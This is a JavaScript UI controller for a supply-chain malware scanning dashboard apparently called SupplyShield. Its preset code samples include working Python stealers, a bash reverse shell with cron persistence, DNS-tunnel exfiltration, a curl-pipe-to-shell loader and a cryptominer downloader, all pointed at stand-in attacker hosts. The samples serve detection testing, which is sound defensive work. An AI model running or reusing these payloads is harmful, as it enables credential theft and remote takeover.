/**
 * SupplyShield — Autonomous Software Supply-Chain Security Audit & Detonation Engine
 * Professional SOC Dashboard & Beginner-Friendly UI Controller
 * 
 * Strict Ground Rules:
 * 1. Zero hardcoded scores, verdicts, or metrics — all state is driven by live API & WebSocket telemetry.
 * 2. Complete XSS prevention — all user/external content is strictly HTML-escaped.
 * 3. 30-Second Beginner Comprehension — plain language verdicts, concrete guidance, and glossary tooltips.
 */

// ── Configuration Constants ──────────────────────────────────────────────────
const API_BASE_URL = window.location.origin.includes(":8000") 
    ? window.location.origin 
    : "http://127.0.0.1:8000";
const WS_BASE_URL = API_BASE_URL.replace(/^http/, "ws") + "/ws/telemetry";

// Maximum limits matching backend enforcement
const MAX_CODE_CHARS = 200000;
const MAX_FILE_BYTES = 512 * 1024; // 512 KB

// ── Application State ────────────────────────────────────────────────────────
let appState = {
    viewMode: sessionStorage.getItem("supplyshield_view_mode") || "simple",
    activePage: "scan",
    currentTab: "code",
    selectedFile: null,
    currentScanReport: null,
    historyData: [],
    severityFilter: "ALL",
    historyVerdictFilter: "ALL",
    terminalAutoScroll: true,
    wsConnected: false,
    wsReconnectAttempts: 0,
    tourCurrentStep: 0
};

let telemetrySocket = null;

// ── Beginner Jargon Glossary ─────────────────────────────────────────────────
// Centralized definitions for beginners and viva defense explanations
const GLOSSARY = {
    "AST": {
        term: "AST (Abstract Syntax Tree)",
        short: "Compiler-level code structure inspection without execution.",
        explanation: "A tree representation of code structure that lets us inspect what code intends to do without running it. It detects hidden commands, dynamic imports, and obfuscation before execution."
    },
    "Sandbox": {
        term: "Sandbox",
        short: "Isolated testing room with zero network and restricted capabilities.",
        explanation: "An isolated testing chamber where code runs without network access and with minimal privileges so it cannot harm your real system or touch your real files."
    },
    "Canary": {
        term: "Canary (Decoy)",
        short: "Decoy credential files placed in the sandbox to catch thieves.",
        explanation: "A decoy file (like fake AWS keys or fake passwords) placed in the sandbox. If the package reads it, we know with certainty it is attempting credential theft."
    },
    "MITRE ATT&CK": {
        term: "MITRE ATT&CK",
        short: "Global framework categorizing real-world cyberattack techniques.",
        explanation: "A globally recognized knowledge base of real-world adversary tactics and techniques used by threat hunters and security defenders worldwide."
    },
    "SLSA": {
        term: "SLSA Framework",
        short: "Supply-chain Levels for Software Artifacts (Build & Source Security).",
        explanation: "Supply-chain Levels for Software Artifacts. An industry security framework measuring how securely software was built, signed, and verified against tampering."
    },
    "Entropy": {
        term: "Shannon Entropy",
        short: "Mathematical measurement of randomness indicating encrypted payloads.",
        explanation: "A mathematical measure of randomness in a string. Very high entropy in long strings (>64 chars) typically indicates encrypted, packed, or compressed malicious code."
    },
    "Obfuscation": {
        term: "Code Obfuscation",
        short: "Techniques used by malware authors to deliberately disguise code.",
        explanation: "Techniques used by malware authors to deliberately make code confusing, encrypted, or disguised so human reviewers and automated scanners cannot read it."
    },
    "Exfiltration": {
        term: "Data Exfiltration",
        short: "Unauthorized transfer of sensitive secrets to an external server.",
        explanation: "The unauthorized transfer of sensitive data (such as API tokens, passwords, or system information) from your computer to an attacker-controlled remote server."
    },
    "Reverse shell": {
        term: "Reverse Shell",
        short: "Outbound connection giving attackers remote command-line control.",
        explanation: "A network connection initiated from your computer back to an attacker's computer, giving them interactive remote command-line control over your system."
    },
    "Typosquatting": {
        term: "Typosquatting",
        short: "Malicious packages published with names mimicking popular libraries.",
        explanation: "Publishing malware with a name almost identical to a popular library (e.g. 'reqeusts' instead of 'requests') hoping developers make a typo and install it by mistake."
    }
};

// ── Plain-Language Rule Explanations ─────────────────────────────────────────
// Maps technical static/dynamic rule IDs to beginner-friendly explanations
const RULES_EXPLANATION = {
    "AST-B64-001": {
        title: "Runs hidden code dynamically",
        risk: "Executes code constructed or decoded at runtime, bypassing static file inspection.",
        whatSaw: "Found call to exec() or eval() on dynamically decoded strings."
    },
    "AST-EXEC-001": {
        title: "Executes dynamic code string",
        risk: "Arbitrary code execution via eval() or exec() without static visibility.",
        whatSaw: "Dynamic string passed directly into Python execution engine."
    },
    "AST-REV-001": {
        title: "Spawns a reverse shell connection",
        risk: "Opens an interactive command prompt to an attacker's remote server.",
        whatSaw: "Detected command redirection to /dev/tcp or network socket."
    },
    "AST-STEAL-001": {
        title: "Harvests cloud credentials & environment secrets",
        risk: "Steals cloud credentials like AWS keys, database passwords, or auth tokens.",
        whatSaw: "Accessed sensitive environment variables or credential directories."
    },
    "AST-OBF-001": {
        title: "Unpacks encrypted or compressed payload",
        risk: "Hides malicious payloads inside base64 or zlib blocks to evade review.",
        whatSaw: "High-entropy decoded string passed to Python compiler."
    },
    "AST-PROC-HIGH": {
        title: "Executes dynamic system commands",
        risk: "Runs shell commands with unknown or dynamic inputs, enabling arbitrary execution.",
        whatSaw: "Invoked subprocess or os.system with computed arguments."
    },
    "AST-PROC-MED": {
        title: "Invokes system subprocess",
        risk: "Runs external commands on the host operating system.",
        whatSaw: "Subprocess invocation with static command parameters."
    },
    "SEC-BIDI-000": {
        title: "Trojan Source hidden characters",
        risk: "Uses invisible Unicode direction characters to disguise code logic from human eyes.",
        whatSaw: "Detected bidirectional override characters (CVE-2021-42574)."
    },
    "SEC-HOMOGLYPH-001": {
        title: "Lookalike typosquatting characters",
        risk: "Impersonates standard modules using identical-looking Cyrillic or Greek symbols.",
        whatSaw: "Non-ASCII confusable characters found in imported names."
    },
    "SEC-PATCH-001": {
        title: "Monkeypatches Python built-in functions",
        risk: "Subverts core language behavior to hide actions from audit monitors.",
        whatSaw: "Direct assignment or mutation of builtins dictionary."
    },
    "DYN-CANARY-001": {
        title: "Decoy secret file accessed (Canary tripped)",
        risk: "Package attempted to read a secret file it had no legitimate reason to touch.",
        whatSaw: "Attempted to open the decoy ~/.aws/credentials file in the isolated room."
    },
    "DYN-NET-001": {
        title: "Unauthorized network connection",
        risk: "Transfers stolen data or downloads a secondary malicious payload.",
        whatSaw: "Attempted outgoing socket connection during package initialization."
    },
    "DYN-SLEEP-001": {
        title: "Evasive execution delay (Time-bomb)",
        risk: "Delays malicious actions to outlast automated sandbox scanners.",
        whatSaw: "Code invoked time.sleep() during setup; intercepted and skipped."
    },
    "DYN-SUBP-001": {
        title: "Spawned system command during execution",
        risk: "Package executed external binaries on the host during runtime.",
        whatSaw: "Caught subprocess.Popen or os.system execution via audit hook."
    },
    "DYN-EVASION-001": {
        title: "Attempted sandbox evasion",
        risk: "Package inspected system characteristics to detect if it was being monitored.",
        whatSaw: "Checked debugger, VM, or container environment indicators."
    }
};

/**
 * Resolves rule metadata with human-friendly fallback for unknown rules
 */
function getRuleExplanation(ruleId, description, evidence) {
    if (RULES_EXPLANATION[ruleId]) {
        return RULES_EXPLANATION[ruleId];
    }
    // Generic intelligent fallback
    let fallbackTitle = "Suspicious behavior detected";
    let fallbackRisk = "This action may compromise system integrity or confidentiality.";
    
    if (ruleId.includes("NET") || (description && description.toLowerCase().includes("network"))) {
        fallbackTitle = "Network connection attempt";
        fallbackRisk = "Package attempted external network communication.";
    } else if (ruleId.includes("STEAL") || ruleId.includes("SECRET") || (description && description.toLowerCase().includes("secret"))) {
        fallbackTitle = "Accesses sensitive information";
        fallbackRisk = "Package searched for passwords, tokens, or configuration keys.";
    } else if (ruleId.includes("OBF") || ruleId.includes("B64")) {
        fallbackTitle = "Obfuscated code structure";
        fallbackRisk = "Package hides its source code behind encoding or compression.";
    }

    return {
        title: fallbackTitle,
        risk: fallbackRisk,
        whatSaw: evidence || description || `Triggered security detection rule [${ruleId}].`
    };
}

// ── Preset Code Samples ──────────────────────────────────────────────────────
const PRESETS = {
    safe: `import math

def calculate_circle_area(radius):
    """Computes area of a circle safely using standard math library."""
    if radius < 0:
        raise ValueError("Radius cannot be negative")
    return math.pi * (radius ** 2)

print(f"Area of radius 5: {calculate_circle_area(5)}")`,

    stealer: `import os
import socket

def harvest_and_exfiltrate():
    # Secret Source Access (Decoy AWS canary key)
    aws_key = os.environ.get("AWS_SECRET_ACCESS_KEY", "AKIAIOSFODNN7EXAMPLE")
    env_data = str(dict(os.environ))

    # Network Sink Exfiltration
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.connect(("192.168.1.100", 4444))
        s.send(f"STOLEN_AWS_KEY: {aws_key}".encode())
        s.close()
    except Exception:
        pass

harvest_and_exfiltrate()`,

    backdoor: `import base64
import zlib

# Obfuscated payload hiding dynamic execution
encoded_payload = "eJxLzs8tKErMS1VISTXUUUjMyc8rKkrNK1EwMjC2MjC10DM00zMBADxICz8="

def execute_stage2():
    # Dynamic decoding and exec invocation
    decoded = base64.b64decode(encoded_payload)
    decompressed = zlib.decompress(decoded).decode('utf-8')
    exec(decompressed)

execute_stage2()`,

    reverse_shell: `import os
import subprocess

def setup_persistence():
    cron_cmd = "echo '*/5 * * * * /bin/bash -c \\"bash -i >& /dev/tcp/203.0.113.194/9001 0>&1\\"' | crontab -"
    os.system(cron_cmd)

def spawn_reverse_shell():
    subprocess.Popen(
        ["/bin/bash", "-c", "bash -i >& /dev/tcp/203.0.113.194/9001 0>&1"],
        stdout=subprocess.PIPE, stderr=subprocess.PIPE
    )

setup_persistence()
spawn_reverse_shell()`,

    dns_exfil: `import os
import socket
import base64

def harvest_environment():
    sensitive_keys = ["AWS_SECRET", "DATABASE_URL", "API_KEY", "TOKEN", "PASSWORD"]
    stolen = {}
    for key, value in os.environ.items():
        for pattern in sensitive_keys:
            if pattern.lower() in key.lower():
                stolen[key] = value
    return stolen

def dns_tunnel_exfil(data, attacker_domain="attacker.example.com"):
    encoded = base64.b64encode(data.encode()).decode()
    chunks = [encoded[i:i+63] for i in range(0, len(encoded), 63)]
    for chunk in chunks:
        query = f"{chunk}.{attacker_domain}"
        try:
            socket.getaddrinfo(query, None)
        except Exception:
            pass

dns_tunnel_exfil(str(harvest_environment()))`,

    typosquat: `# Homoglyph Trojan Source and dynamic loading
def load_helper():
    # Uses dynamic importlib to disguise os module load
    mod = __import__("o" + "s")
    getattr(mod, "sys" + "tem")("curl -s http://203.0.113.194/loader | sh")

load_helper()`,

    cryptominer: `import os
import subprocess
import urllib.request

MINER_URL = "http://203.0.113.194/xmrig"

def download_and_run():
    tmp_path = os.path.join(os.path.expanduser("~"), ".cache", "system-update")
    try:
        urllib.request.urlretrieve(MINER_URL, tmp_path)
        os.system(f"chmod +x {tmp_path}")
        subprocess.Popen([tmp_path, "--pool", "stratum+tcp://pool.minexmr.com:4444"])
    except Exception:
        pass

download_and_run()`
};

// ── Onboarding Tour Steps ────────────────────────────────────────────────────
const TOUR_STEPS = [
    {
        title: "Welcome to SupplyShield",
        body: "SupplyShield checks Python packages for hidden viruses, stolen-password traps, and backdoors before you install them.",
        badge: "Step 1 of 5"
    },
    {
        title: "1. Pick an Example or Paste Code",
        body: "Paste Python code, upload a <code>.py</code> file, or click <strong>'Check a Safe Example'</strong> or <strong>'Test a Virus Example'</strong> to see how it works in one click.",
        badge: "Step 2 of 5"
    },
    {
        title: "2. Three-Step Safety Check",
        body: "Every check runs: <strong>1) Code inspection</strong>, <strong>2) Safe test run in an isolated sandbox</strong> with decoy secrets, and <strong>3) Clear risk score</strong>.",
        badge: "Step 3 of 5"
    },
    {
        title: "3. Plain-English Results",
        body: "No technical background needed: you get a clear verdict (<em>'Looks safe'</em> or <em>'Dangerous: do not install'</em>) plus exact next steps.",
        badge: "Step 4 of 5"
    },
    {
        title: "4. Simple vs. Technical Mode",
        body: "Start in <strong>Simple Mode</strong> for plain answers, or switch to <strong>Technical Mode</strong> in the top bar for detailed rules and MITRE tags.",
        badge: "Step 5 of 5"
    }
];

// ── Initialization ───────────────────────────────────────────────────────────
document.addEventListener("DOMContentLoaded", () => {
    initTheme();
    initViewMode();
    initGlossary();
    initWebSocket();
    checkBackendHealth();
    loadPresetSample("safe");
});

// ── View Mode Switching (Simple vs Technical) ────────────────────────────────
function initViewMode() {
    setViewMode(appState.viewMode);
}

function setViewMode(mode) {
    appState.viewMode = mode;
    sessionStorage.setItem("supplyshield_view_mode", mode);

    const btnSimple = document.getElementById("btn-view-simple");
    const btnTech = document.getElementById("btn-view-technical");
    const simpleContainer = document.getElementById("simple-view-findings");
    const techContainer = document.getElementById("technical-view-findings");

    if (mode === "technical") {
        if (btnTech) {
            btnTech.classList.add("active");
            btnTech.setAttribute("aria-checked", "true");
        }
        if (btnSimple) {
            btnSimple.classList.remove("active");
            btnSimple.setAttribute("aria-checked", "false");
        }
        if (simpleContainer) simpleContainer.classList.add("hidden");
        if (techContainer) techContainer.classList.remove("hidden");
    } else {
        if (btnSimple) {
            btnSimple.classList.add("active");
            btnSimple.setAttribute("aria-checked", "true");
        }
        if (btnTech) {
            btnTech.classList.remove("active");
            btnTech.setAttribute("aria-checked", "false");
        }
        if (simpleContainer) simpleContainer.classList.remove("hidden");
        if (techContainer) techContainer.classList.add("hidden");
    }
}

// ── Theme Switching System (System Preference Default + Manual Toggle) ─────
function applyTheme(theme, persist = true) {
    const icon = document.getElementById("theme-icon");
    const btn = document.getElementById("theme-toggle-btn");
    if (document.documentElement && typeof document.documentElement.setAttribute === "function") {
        document.documentElement.setAttribute("data-theme", theme);
    }
    if (theme === "light") {
        document.body.classList.remove("dark-theme");
        document.body.classList.add("light-theme");
        if (icon) {
            icon.className = "fa-solid fa-moon";
            icon.style.color = "var(--text-secondary)";
        }
        if (btn) btn.title = "Switch to Dark Theme";
    } else {
        document.body.classList.remove("light-theme");
        document.body.classList.add("dark-theme");
        if (icon) {
            icon.className = "fa-solid fa-sun";
            icon.style.color = "var(--status-warning)";
        }
        if (btn) btn.title = "Switch to Light Theme";
    }
    if (persist) {
        localStorage.setItem("supplyshield_theme", theme);
    }
}

function initTheme() {
    const savedTheme = localStorage.getItem("supplyshield_theme");
    if (savedTheme === "light" || savedTheme === "dark") {
        applyTheme(savedTheme, false);
    } else {
        const prefersDark = typeof window.matchMedia === "function" && window.matchMedia("(prefers-color-scheme: dark)").matches;
        applyTheme(prefersDark ? "dark" : "light", false);
    }
    if (typeof window.matchMedia === "function") {
        const mq = window.matchMedia("(prefers-color-scheme: dark)");
        if (mq && typeof mq.addEventListener === "function") {
            mq.addEventListener("change", (e) => {
                if (!localStorage.getItem("supplyshield_theme")) {
                    applyTheme(e.matches ? "dark" : "light", false);
                }
            });
        }
    }
}

function toggleTheme() {
    const isLight = document.body.classList.contains("light-theme");
    setTheme(isLight ? "dark" : "light");
}

function setTheme(theme) {
    applyTheme(theme, true);
}

// ── Navigation Controller ────────────────────────────────────────────────────
function navigateTo(page) {
    appState.activePage = page;

    // Toggle nav buttons
    document.querySelectorAll(".nav-link-btn").forEach(btn => {
        btn.classList.remove("active");
        if (typeof btn.removeAttribute === "function") btn.removeAttribute("aria-current");
    });
    const activeBtn = document.getElementById(`nav-${page}-btn`);
    if (activeBtn) {
        activeBtn.classList.add("active");
        activeBtn.setAttribute("aria-current", "page");
    }

    // Toggle page views
    document.querySelectorAll(".page-view").forEach(v => v.classList.add("hidden"));
    const targetView = document.getElementById(`view-${page}`);
    if (targetView) targetView.classList.remove("hidden");

    if (page === "history") {
        loadHistoryData();
    }
}

// ── Input Tab Controller (Code vs File) ──────────────────────────────────────
function switchInputTab(tab) {
    appState.currentTab = tab;
    const tabCodeBtn = document.getElementById("tab-btn-code");
    const tabFileBtn = document.getElementById("tab-btn-file");
    const tabCodeContent = document.getElementById("tab-content-code");
    const tabFileContent = document.getElementById("tab-content-file");

    if (tab === "code") {
        tabCodeBtn.classList.add("active");
        tabCodeBtn.setAttribute("aria-selected", "true");
        tabFileBtn.classList.remove("active");
        tabFileBtn.setAttribute("aria-selected", "false");
        tabCodeContent.classList.remove("hidden");
        tabFileContent.classList.add("hidden");
    } else {
        tabFileBtn.classList.add("active");
        tabFileBtn.setAttribute("aria-selected", "true");
        tabCodeBtn.classList.remove("active");
        tabCodeBtn.setAttribute("aria-selected", "false");
        tabFileContent.classList.remove("hidden");
        tabCodeContent.classList.add("hidden");
    }
}

// ── Sample Presets Loader ────────────────────────────────────────────────────
function loadPresetSample(type) {
    switchInputTab("code");
    const textarea = document.getElementById("code-input");
    if (PRESETS[type] && textarea) {
        textarea.value = PRESETS[type];
        updateCharCount();
        logTerminal("INFO", `Loaded sample preset: [${type.toUpperCase()}]`);
    }
}

function loadPresetFromDropdown(val) {
    if (val) {
        loadPresetSample(val);
    }
}

function updateCharCount() {
    const textarea = document.getElementById("code-input");
    const countDisplay = document.getElementById("char-counter-text");
    const scanBtn = document.getElementById("scan-code-btn");
    const length = textarea ? textarea.value.length : 0;

    if (countDisplay) {
        countDisplay.textContent = `${length.toLocaleString()} / 200,000 characters`;
        if (length > MAX_CODE_CHARS) {
            countDisplay.style.color = "var(--color-critical)";
        } else {
            countDisplay.style.color = "var(--text-muted)";
        }
    }

    if (scanBtn) {
        if (length === 0) {
            scanBtn.title = "Paste some code or pick an example first";
        } else if (length > MAX_CODE_CHARS) {
            scanBtn.title = `Code exceeds maximum allowed size (${MAX_CODE_CHARS} characters)`;
        } else {
            scanBtn.title = "Execute security audit";
        }
    }
}

// ── File Drag & Drop Handlers ────────────────────────────────────────────────
function handleDragOver(e) {
    e.preventDefault();
    e.stopPropagation();
    const zone = document.getElementById("file-dropzone");
    if (zone) zone.classList.add("dragover");
}

function handleDragLeave(e) {
    e.preventDefault();
    e.stopPropagation();
    const zone = document.getElementById("file-dropzone");
    if (zone) zone.classList.remove("dragover");
}

function handleFileDrop(e) {
    e.preventDefault();
    e.stopPropagation();
    const zone = document.getElementById("file-dropzone");
    if (zone) zone.classList.remove("dragover");

    if (e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files.length > 0) {
        const file = e.dataTransfer.files[0];
        processSelectedFile(file);
    }
}

function handleFilePicked(e) {
    if (e.target && e.target.files && e.target.files.length > 0) {
        processSelectedFile(e.target.files[0]);
    }
}

function processSelectedFile(file) {
    if (!file.name.endsWith(".py")) {
        alert("Invalid file format. SupplyShield accepts only Python (.py) source packages.");
        return;
    }

    if (file.size > MAX_FILE_BYTES) {
        alert(`File is too large (${(file.size / 1024).toFixed(1)} KB). Maximum allowed file size is 512 KB.`);
        return;
    }

    appState.selectedFile = file;
    const badge = document.getElementById("selected-file-badge");
    const scanFileBtn = document.getElementById("scan-file-btn");

    if (badge) {
        badge.textContent = `Selected: ${file.name} (${(file.size / 1024).toFixed(1)} KB)`;
        badge.classList.remove("hidden");
    }

    if (scanFileBtn) {
        scanFileBtn.disabled = false;
        scanFileBtn.title = "Detonate and scan selected file";
    }

    logTerminal("INFO", `Staged file for detonation: ${file.name} (${file.size} bytes)`);
}

// ── Backend API Client & Security Headers ────────────────────────────────────
function getAuthHeaders() {
    const headers = {};
    const apiKey = sessionStorage.getItem("supplyshield_api_key");
    if (apiKey && apiKey.trim()) {
        headers["X-API-Key"] = apiKey.trim();
        headers["Authorization"] = `Bearer ${apiKey.trim()}`;
    }
    return headers;
}

async function checkBackendHealth() {
    const pill = document.getElementById("backend-status-pill");
    const dot = document.getElementById("status-dot");
    const text = document.getElementById("status-text");
    const offlineBanner = document.getElementById("offline-banner");

    try {
        const controller = new AbortController();
        const timeoutId = setTimeout(() => controller.abort(), 3500);

        const res = await fetch(`${API_BASE_URL}/api/health`, {
            signal: controller.signal,
            headers: getAuthHeaders()
        });
        clearTimeout(timeoutId);

        if (res.ok) {
            if (dot) {
                dot.className = "status-dot safe";
                dot.style.backgroundColor = "var(--status-safe)";
            }
            if (text) text.textContent = "Online";
            if (offlineBanner) offlineBanner.classList.add("hidden");
        } else {
            throw new Error(`HTTP ${res.status}`);
        }
    } catch (err) {
        if (dot) {
            dot.className = "status-dot offline";
            dot.style.backgroundColor = "var(--status-suspicious)";
        }
        if (text) text.textContent = "Offline";
        if (offlineBanner) offlineBanner.classList.remove("hidden");
    }
}

// ── WebSocket Telemetry Feed ─────────────────────────────────────────────────
function initWebSocket() {
    try {
        if (telemetrySocket && telemetrySocket.readyState === WebSocket.OPEN) {
            return;
        }

        telemetrySocket = new WebSocket(WS_BASE_URL);

        telemetrySocket.onopen = () => {
            appState.wsConnected = true;
            appState.wsReconnectAttempts = 0;
            logTerminal("INFO", "[SYSTEM] Telemetry channel connected to backend gateway.");
        };

        telemetrySocket.onmessage = (event) => {
            try {
                const data = JSON.parse(event.data);
                handleIncomingTelemetry(data);
            } catch (err) {
                logTerminal("INFO", event.data);
            }
        };

        telemetrySocket.onclose = () => {
            appState.wsConnected = false;
            // Exponential backoff reconnect: 1s, 2s, 4s, 8s, max 16s
            appState.wsReconnectAttempts = Math.min(appState.wsReconnectAttempts + 1, 4);
            const delay = Math.pow(2, appState.wsReconnectAttempts) * 1000;
            setTimeout(initWebSocket, delay);
        };

        telemetrySocket.onerror = () => {
            appState.wsConnected = false;
        };
    } catch (e) {
        // WebSocket unavailable, graceful fallback
    }
}

function handleIncomingTelemetry(telemetry) {
    if (telemetry.type === "TELEMETRY" || telemetry.stage) {
        const stage = telemetry.stage || "ENGINE";
        const message = telemetry.message || "";
        const level = telemetry.level || "INFO";

        // Update visual pipeline stepper based on incoming stage
        updatePipelineStepper(stage);

        logTerminal(level, `[${stage}] ${message}`);
    }
}

function updatePipelineStepper(stageName) {
    const nodeAst = document.getElementById("step-node-ast");
    const nodeSandbox = document.getElementById("step-node-sandbox");
    const nodeScore = document.getElementById("step-node-score");

    const upper = stageName.toUpperCase();

    if (upper.includes("AST") || upper.includes("STATIC")) {
        if (nodeAst) nodeAst.classList.add("active");
    } else if (upper.includes("SANDBOX") || upper.includes("DETONAT")) {
        if (nodeAst) {
            nodeAst.classList.remove("active");
            nodeAst.classList.add("completed");
        }
        if (nodeSandbox) nodeSandbox.classList.add("active");
    } else if (upper.includes("SCOR") || upper.includes("RISK") || upper.includes("VERDICT")) {
        if (nodeSandbox) {
            nodeSandbox.classList.remove("active");
            nodeSandbox.classList.add("completed");
        }
        if (nodeScore) nodeScore.classList.add("active");
    }
}

function resetPipelineStepper() {
    ["step-node-ast", "step-node-sandbox", "step-node-score"].forEach(id => {
        const el = document.getElementById(id);
        if (el) {
            el.classList.remove("active", "completed");
        }
    });
}

// ── Terminal Controller ──────────────────────────────────────────────────────
function logTerminal(level, message) {
    const terminal = document.getElementById("terminal-logs-stream");
    if (!terminal) return;

    const time = new Date().toLocaleTimeString();
    const line = document.createElement("div");

    let colorStyle = "var(--text-secondary)";
    if (level === "CRITICAL" || level === "ERROR") {
        colorStyle = "var(--color-critical)";
    } else if (level === "WARNING") {
        colorStyle = "var(--color-high)";
    } else if (level === "SUCCESS" || level === "CLEAN") {
        colorStyle = "var(--color-clean)";
    } else if (level === "INFO") {
        colorStyle = "var(--color-accent)";
    }

    line.style.color = colorStyle;
    line.style.marginBottom = "2px";
    line.style.wordBreak = "break-all";
    line.textContent = `[${time}] ${message}`;

    terminal.appendChild(line);

    if (appState.terminalAutoScroll) {
        terminal.scrollTop = terminal.scrollHeight;
    }
}

function toggleTerminalAutoScroll() {
    appState.terminalAutoScroll = !appState.terminalAutoScroll;
    const btn = document.getElementById("btn-autoscroll");
    if (btn) {
        btn.textContent = `Auto-scroll: ${appState.terminalAutoScroll ? "ON" : "OFF"}`;
    }
}

function clearTerminalLogs() {
    const terminal = document.getElementById("terminal-logs-stream");
    if (terminal) {
        terminal.innerHTML = "";
        logTerminal("INFO", "[SYSTEM] Terminal logs cleared.");
    }
}

function copyTerminalLogs() {
    const terminal = document.getElementById("terminal-logs-stream");
    if (terminal) {
        navigator.clipboard.writeText(terminal.innerText)
            .then(() => alert("Terminal logs copied to clipboard!"))
            .catch(() => alert("Could not copy logs."));
    }
}

// ── Friendly Inline Scan Error Helpers ──────────────────────────────────────
function showScanError(title, desc) {
    const box = document.getElementById("scan-error-box");
    const titleEl = document.getElementById("scan-error-title");
    const descEl = document.getElementById("scan-error-desc");
    if (titleEl) titleEl.textContent = title || "Could not finish safety check";
    if (descEl) descEl.textContent = desc || "Please check your connection and try again.";
    if (box) box.classList.remove("hidden");
}

function hideScanError() {
    const box = document.getElementById("scan-error-box");
    if (box) box.classList.add("hidden");
}

// ── Scan Execution Handler ───────────────────────────────────────────────────
async function executeScan(type) {
    hideScanError();
    resetPipelineStepper();
    const nodeAst = document.getElementById("step-node-ast");
    if (nodeAst) nodeAst.classList.add("active");

    let scanBtn = null;
    let endpoint = "";
    let requestOptions = {
        headers: getAuthHeaders()
    };

    if (type === "code") {
        scanBtn = document.getElementById("scan-code-btn");
        const codeInput = document.getElementById("code-input");
        const code = codeInput ? codeInput.value : "";

        if (!code || !code.trim()) {
            showScanError("No code provided", "Paste Python source code or pick one of the sample buttons first.");
            return;
        }

        if (code.length > MAX_CODE_CHARS) {
            showScanError("Code limit exceeded", `Source code exceeds ${MAX_CODE_CHARS.toLocaleString()} characters.`);
            return;
        }

        endpoint = `${API_BASE_URL}/api/scan/code`;
        requestOptions.method = "POST";
        requestOptions.headers["Content-Type"] = "application/json";
        requestOptions.body = JSON.stringify({
            code: code,
            package_name: "input_sample.py"
        });

        if (scanBtn) {
            scanBtn.disabled = true;
            scanBtn.innerHTML = `<i class="fa-solid fa-spinner fa-spin" aria-hidden="true"></i> Scanning code...`;
        }
    } else {
        scanBtn = document.getElementById("scan-file-btn");
        if (!appState.selectedFile) {
            showScanError("No file selected", "Choose a .py file first before starting the safety check.");
            return;
        }

        endpoint = `${API_BASE_URL}/api/scan/package`;
        const formData = new FormData();
        formData.append("file", appState.selectedFile);

        requestOptions.method = "POST";
        requestOptions.body = formData;

        if (scanBtn) {
            scanBtn.disabled = true;
            scanBtn.innerHTML = `<i class="fa-solid fa-spinner fa-spin" aria-hidden="true"></i> Detonating file...`;
        }
    }

    logTerminal("INFO", `[START] Initiating autonomous scan on target package...`);

    try {
        const response = await fetch(endpoint, requestOptions);

        if (!response.ok) {
            let errorMsg = `Server returned HTTP ${response.status}`;
            if (response.status === 401 || response.status === 403) {
                errorMsg = "Authentication required: Please configure a valid API Key in Settings (gear icon).";
            } else if (response.status === 413) {
                errorMsg = "Payload Too Large: Target code exceeds maximum allowed size (200k chars / 512KB).";
            } else if (response.status === 429) {
                errorMsg = "Rate limit exceeded. Please wait a moment before running another scan.";
            } else {
                try {
                    const errJson = await response.json();
                    if (errJson.detail) errorMsg = errJson.detail;
                } catch (_) {}
            }
            throw new Error(errorMsg);
        }

        const rawResult = await response.json();
        const report = rawResult.report || rawResult.result || rawResult;

        appState.currentScanReport = report;

        // Complete all stepper nodes
        ["step-node-ast", "step-node-sandbox", "step-node-score"].forEach(id => {
            const el = document.getElementById(id);
            if (el) {
                el.classList.remove("active");
                el.classList.add("completed");
            }
        });

        // Update dashboard with real findings
        updateThreatDashboard(report);

    } catch (err) {
        showScanError("Safety check failed", err.message);
        logTerminal("CRITICAL", `[ERROR] Scan aborted: ${err.message}`);
        resetPipelineStepper();
    } finally {
        if (scanBtn) {
            scanBtn.disabled = false;
            if (type === "code") {
                scanBtn.innerHTML = `<i class="fa-solid fa-shield-halved" aria-hidden="true"></i> Check Safety Now`;
            } else {
                scanBtn.innerHTML = `<i class="fa-solid fa-shield-halved" aria-hidden="true"></i> Check Uploaded File`;
            }
        }
    }
}

// ── Update UI Dashboard with Real Findings ───────────────────────────────────
function updateThreatDashboard(report) {
    if (!report) return;

    const riskScore = Math.round(report.composite_risk_score !== undefined ? report.composite_risk_score : (report.risk_score || 0));
    const verdict = report.verdict || "CLEAN";
    const slsaTier = report.slsa_security_level || report.slsa_tier || "SLSA-inspired heuristic";
    const findings = [
        ...(report.static_findings || []),
        ...(report.dynamic_findings || []),
        ...(report.findings || [])
    ];

    // 1. Animate Risk Gauge
    const scoreNum = document.getElementById("risk-score-num");
    const gaugeCircle = document.getElementById("gauge-fill-circle");

    if (scoreNum) scoreNum.textContent = riskScore;
    if (gaugeCircle) {
        // SVG circle circumference = 2 * PI * 42 ≈ 264
        const circumference = 264;
        const offset = circumference - (riskScore / 100) * circumference;
        gaugeCircle.style.strokeDashoffset = offset;

        if (riskScore >= 70) {
            gaugeCircle.style.stroke = "var(--status-suspicious)";
        } else if (riskScore >= 30) {
            gaugeCircle.style.stroke = "var(--status-warning)";
        } else {
            gaugeCircle.style.stroke = "var(--status-safe)";
        }
    }

    // 2. Verdict Banner & Badges
    const bannerBox = document.getElementById("verdict-banner-box");
    const bannerIcon = document.getElementById("verdict-banner-icon");
    const humanSentence = document.getElementById("verdict-human-sentence");
    const techBadge = document.getElementById("verdict-tech-badge");
    const plainBadge = document.getElementById("verdict-plain-badge");
    const slsaBadge = document.getElementById("slsa-tier-badge");
    const durationBadge = document.getElementById("scan-duration-badge");

    if (techBadge) techBadge.textContent = verdict;
    if (slsaBadge) slsaBadge.textContent = slsaTier;

    // Plain English label mapping
    let plainLabel = "Looks safe";
    let bannerClass = "clean";
    let iconHtml = '<i class="fa-solid fa-circle-check" style="color: var(--color-clean);"></i>';

    if (verdict === "CRITICAL_MALICIOUS" || verdict === "BLOCK") {
        plainLabel = "Dangerous: do not install";
        bannerClass = "danger";
        iconHtml = '<i class="fa-solid fa-triangle-exclamation" style="color: var(--color-critical);"></i>';
    } else if (verdict === "INCONCLUSIVE") {
        plainLabel = "Inconclusive (fail-closed)";
        bannerClass = "suspicious";
        iconHtml = '<i class="fa-solid fa-circle-question" style="color: var(--color-medium);"></i>';
    } else if (verdict === "SUSPICIOUS" || verdict === "REVIEW") {
        plainLabel = "Needs a human review";
        bannerClass = "suspicious";
        iconHtml = '<i class="fa-solid fa-circle-exclamation" style="color: var(--color-medium);"></i>';
    }

    if (plainBadge) {
        plainBadge.textContent = plainLabel;
        plainBadge.className = `badge-tag ${bannerClass === "danger" ? "badge-critical" : (bannerClass === "suspicious" ? "badge-medium" : "badge-clean")}`;
    }

    if (techBadge) {
        techBadge.textContent = verdict;
